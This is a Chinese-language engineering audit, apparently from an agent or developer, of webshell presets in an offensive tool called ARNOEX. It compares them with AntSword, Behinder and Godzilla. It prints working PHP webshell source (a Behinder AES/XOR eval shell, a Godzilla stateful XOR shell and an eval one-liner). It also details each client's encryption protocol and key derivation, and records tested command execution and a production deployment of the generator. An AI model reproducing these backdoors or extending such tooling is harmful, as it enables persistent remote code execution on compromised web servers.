# WebShell 预设兼容性审计（2026-12-17）

结论先行：**只有 `php-behinder` 与菜刀/蚁剑 eval 型 PHP 一句话是真正对得上主流工具实现的；`php-xor` 不是原版哥斯拉；`jsp-cmd`/`asp-cmd`/`aspx-cmd` 只保证 ARNOEX 自带 `cmd`/`raw` 协议，不能直接冒充 AntSword/菜刀默认脚本。** 其余 PHP 预设（base64/gzinflate/自定义 XOR）与 ARNOEX 客户端自洽，并已用真实 PHP 8.4 验证。

## 参考实现与原理

参考仓库（下载到构建机临时目录分析，未带入生产）：

- 蚁剑 AntSword：<https://github.com/AntSwordProject/antSword>（`source/core/**`）
- 冰蝎 Behinder：<https://github.com/rebeyond/Behinder>（README/release）；PHP 标准壳与 `Behinder_v3.0_Beta_1.zip` 来自 <https://github.com/tennc/webshell> 的 `Behinder/`
- 哥斯拉 Godzilla：<https://github.com/BeichenDream/Godzilla>（README）；PHP 样例壳来自 `tennc/webshell` 的 `Godzilla/`

### 1. AntSword（蚁剑）

- **PHP**：`core/php/encoder/base64.js` 把实际 PHP 代码放在一个随机参数里并 base64 编码，密码参数 `pwd` 的值是：
  `@eval(@base64_decode($_POST['<randomID>']));`
  由服务端 `<?php @eval($_POST['ant']);?>` 执行。因此 **纯 eval 一句话（参数名一致，默认 `ant`）就能被 AntSword 默认 PHP 编码直接驱动**；`php-eval`（`pass`）同理，只要客户端密码填 `pass`。
- **JSP**：`core/jsp/template/base.js` 等模板里是 base64 编码的 **Java 编译后 class 字节**；`core/jsp/index.js` 发送 class 数据，由专用 AntSword JSP 壳用 `ClassLoader.defineClass` 加载执行。它不是“提交一条 OS 命令”的 JSP。
- **ASP**：`core/asp/index.js` 生成 VBScript 自解码包装（`eval("Execute...")` / hex 编码），需要 `eval` 型 ASP 壳。
- **ASPX**：使用 .NET Assembly 类加载（编码器 base64/hex/url_unicode 对程序集处理），需要 AntSword 专用 ASPX 壳。

### 2. Behinder（冰蝎 v3）

官方 PHP 标准壳（`tennc/webshell/Behinder/shell.php`）关键逻辑：

```php
$key="<16_HEX_CHARS>";              // md5(连接密码) 的前 16 位，由部署者显式设置
$_SESSION['k']=$key;
$post=file_get_contents("php://input");
if(!extension_loaded('openssl')){ ... base64_decode + XOR $key[$i+1&15] ... }
else { $post=openssl_decrypt($post, "AES128", $key); }
$arr=explode('|',$post); $func=$arr[0]; $params=$arr[1];
class C{public function __invoke($p){eval($p."");}}
@call_user_func(new C(),$params);
```

- 密钥：`md5(连接密码)` 的前 16 个十六进制字符；必须显式设置，不内置默认值。
- 客户端：`Behinder.jar` 的 `net.rebeyond.behinder.core.Crypt.EncryptForPhp` 使用 **AES/CBC/PKCS5Padding + 16 字节全零 IV**；`Utils.getData` 对 `php` 构造明文 `assert|eval(base64_decode('<base64(参数类字节)>'));`，AES 加密后再 Base64 编码作为请求体；Content-Type `application/octet-stream`。
- ARNOEX `ProtoBehinder`：`encryptBehinder` 生成 `assert|` + 代码 → AES-128-CBC（零 IV、PKCS#7（与 PKCS5 在 16 字节块下等价））→ 标准 Base64 作为原始请求体。与官方协议逐字节同构。
- ARNOEX `tmplPHPBehinder` 与官方 `shell.php` 逻辑一致（少了 `REQUEST_METHOD==='POST'` 判断与 `eval($p."")` 的字符串拼接，不影响行为）。

### 3. Godzilla（哥斯拉）

`tennc/webshell/Godzilla/20220213_03.php`（PHP_XOR_BASE64）与 `20220213_02.php`（PHP_XOR_RAW）逻辑：

```php
function encode($D,$K){ for($i=0;$i<strlen($D);$i++){ $c=$K[$i+1&15]; $D[$i]^=$c; } return $D; }
$pass='pass'; $payloadName='payload'; $key='3c6e0b8a9c15224a'; // md5("key")[:16]
$data=encode(base64_decode($_POST[$pass]),$key);
if(isset($_SESSION[$payloadName])){
    $payload=encode($_SESSION[$payloadName],$key);
    if(strpos($payload,"getBasicsInfo")===false){ $payload=encode($payload,$key); }
    eval($payload);
    echo substr(md5($pass.$key),0,16);
    echo base64_encode(encode(@run($data),$key));
    echo substr(md5($pass.$key),16);
}else{
    if(strpos($data,"getBasicsInfo")!==false){ $_SESSION[$payloadName]=encode($data,$key); }
}
```

- 原版是 **有状态动态 payload 协议**：首次请求提交包含 `getBasicsInfo` 的 PHP 代码存入 `$_SESSION['payload']`，之后请求只发送命令数据，由 `run($data)` 执行业务，并在响应前后拼接 `md5(pass+key)` 前后半段。
- 与 ARNOEX `php-xor` 的 `base64_decode → XOR($key[(i+1)&15]) → eval` 无状态简化壳 **完全不同**。原版 Godzilla 客户端连不上 ARNOEX 的 `php-xor` 壳；ARNOEX 的 `xor` 客户端也连不上原版 Godzilla 壳。

## 兼容性矩阵

| 预设 | ARNOEX 客户端 ↔ ARNOEX 生成壳 | 外部工具兼容性 | 结论/说明 |
|---|---|---|---|
| `php-eval` | ✅ 真实 PHP 8.4 通过（raw） | ✅ 菜刀/蚁剑 eval 型（参数名一致时）；AntSword 用 `pass` 密码即可 | 纯 eval 壳，`php-eval` 与 `antsword-php` 仅参数名不同 |
| `antsword-php` | ✅ 真实 PHP 8.4 通过（raw）；✅ AntSword base64 自解码包装模拟请求通过 | ✅ AntSword PHP 默认编码（`ant` 参数） | 壳兼容 AntSword 默认 PHP；ARNOEX 客户端只发 raw，不复刻 AntSword 的随机参数/标签协议 |
| `php-base64` | ✅ 真实 PHP 8.4 通过（base64） | ⚠️ 需要外部客户端使用“同参数名 base64 eval”模式；不是 AntSword 默认包装 | 与 ARNOEX 自洽 |
| `php-gzinflate` | ✅ 真实 PHP 8.4 通过（gzinflate） | ⚠️ 需要外部客户端同款 `gzinflate(base64_decode(...))` 包装 | Go raw DEFLATE + base64 与 PHP `gzinflate` 实测兼容 |
| `php-xor` | ✅ 真实 PHP 8.4 通过（xor） | ❌ 原版 Godzilla 不兼容 | 仅 ARNOEX 自定义简化壳；已改名/改描述，不再标 godzilla |
| `php-behinder` | ✅ 真实 PHP 8.4 通过（behinder）；✅ ARNOEX 客户端对官方 `Behinder/shell.php` Ping + `Exec("id")` 返回 `uid=1000(kali)...` | ✅ Behinder v3 官方 PHP 壳协议互通（Key 需为 md5(连接密码)[:16]） | 真正双向兼容的预设 |
| `jsp-cmd` | 仅静态检查；ARNOEX `cmd` 直连按代码可通（依赖目标 JSP 容器） | ❌ 不是 AntSword 默认 JSP（其上传 Java class 字节）；菜刀默认 JSP 亦非此直连命令模式 | 仅 ARNOEX `cmd` 自用壳 |
| `asp-cmd` | 仅静态检查；ARNOEX `cmd` 直连按代码可通（依赖 IIS/ASP） | ❌ 不是 AntSword/菜刀默认 eval 型 ASP 壳 | 仅 ARNOEX `cmd` 自用壳 |
| `aspx-cmd` | 仅静态检查；ARNOEX `raw` 发 JScript 代码给 JScript eval 壳（依赖 ASP.NET） | ⚠️ 仅与支持 JScript eval 的外部客户端可能兼容；❌ 不兼容 AntSword ASPX 默认（.NET Assembly 类加载） | 仅 ARNOEX `raw` 自用壳 |

运行时验证只覆盖有 PHP 8.4.27 的 Kali：**6 个 PHP 预设全部通过** `TestPHPGeneratedShellsAgainstPHP`；官方 Behinder 壳测试为一次性临时测试（见 `docs/无限制工作台.md` 相关记录）；JSP/ASP/ASPX 未在 Tomcat/IIS 上实跑，结论来自 AntSword 源码与模板静态分析。

## 本轮修正

- `webshell/generate.go`：
  - `php-xor`：Tool 从 `godzilla` 改为 `custom`，名称/描述明确“非原版哥斯拉、不互通”。
  - `jsp-cmd`/`asp-cmd`/`aspx-cmd`：Tool 从 `chopper` 改为 `custom`，描述明确是 ARNOEX cmd/raw 直连壳，不与 AntSword 默认协议互通。
  - `php-base64`/`php-gzinflate`：Tool 从 `chopper` 改为 `custom`，描述改为 ARNOEX 协议自洽，不暗示 AntSword 默认兼容。
  - `php-eval`/`antsword-php` 保留 Chopper/AntSword eval 兼容描述（有 AntSword 源码与运行时包装请求验证）。
  - `php-behinder` 补充密钥派生说明；新增 `KeyFromPassword(password)` = `md5(password)[:16]`。
- `webshell/types.go`：移除 `DefaultKey` 常量；生成 xor/behinder 壳必须由调用方显式提供密钥，不再回退到固定默认值。
- `webshell/php_runtime_test.go`：新增真实 PHP 服务器集成测试（6 个 PHP 预设 + AntSword base64 包装请求 + 密钥派生）。
- `web/src/app/(main)/function/unrestricted/page.tsx`：生成 Shell 弹窗对 Behinder 显示密钥派生提示、对 `php-xor` 显示不兼容原版 Godzilla 提示。

## 仍未实现（如需要可继续）

- **原版 Godzilla 的 PHP_XOR_BASE64/RAW 协议**：需要内置其动态 payload 模板与实现 `getBasicsInfo`/`$_SESSION['payload']`/`run($data)`/md5 响应包裹；当前没有 Godzilla jar 的 payload 生成器，未实现。
- **AntSword 专用 JSP/ASPX 壳模板**：需生成 AntSword 的 Java class / .NET Assembly 加载壳；当前 `jsp-cmd`/`aspx-cmd` 是自用直连壳。
- **菜刀（Chopper）私有协议**：无公开源码，未做逐字节对比，仅对 eval 型 PHP 一句话按公开行为判定兼容。

## 构建与部署（v1.1.6，2026-12-17 17:18）

- Kali：`go test ./webshell -count=1 -v` 全通过（含真实 PHP 8.4 的 6 个 PHP 预设、AntSword 包装请求、`KeyFromPassword`）；`go test ./... -count=1` 全通过；`npm run typecheck`、`npm test`、`npm run build:static` 通过。
- 产物：`arnoex-v1.1.6-webshell-compat-windows-amd64.exe`，55,292,416 字节，SHA-256 `8938ad91a319af71fdbca76206f16b5cf4379bc85be627f445c6f57f79b0d794`。
- 生产部署：旧 v1.1.5 备份 `arnoex.exe.bak-v1.1.6-precompat-20261217-171836`；新 PID **37552**（8787/8788 同 PID）；`/api/health` → `v1.1.6`；日志 `data\logs\arnoex-v1.1.6-webshell-compat-20261217-171836.*`（17 行，panic/fatal 0）；入口 `/assets/index-D_L2GP1G.js`；工作台懒加载 chunk `/assets/page-CQKV-Zqv.js` 含 Behinder 密钥提示「md5(连接密码)」。
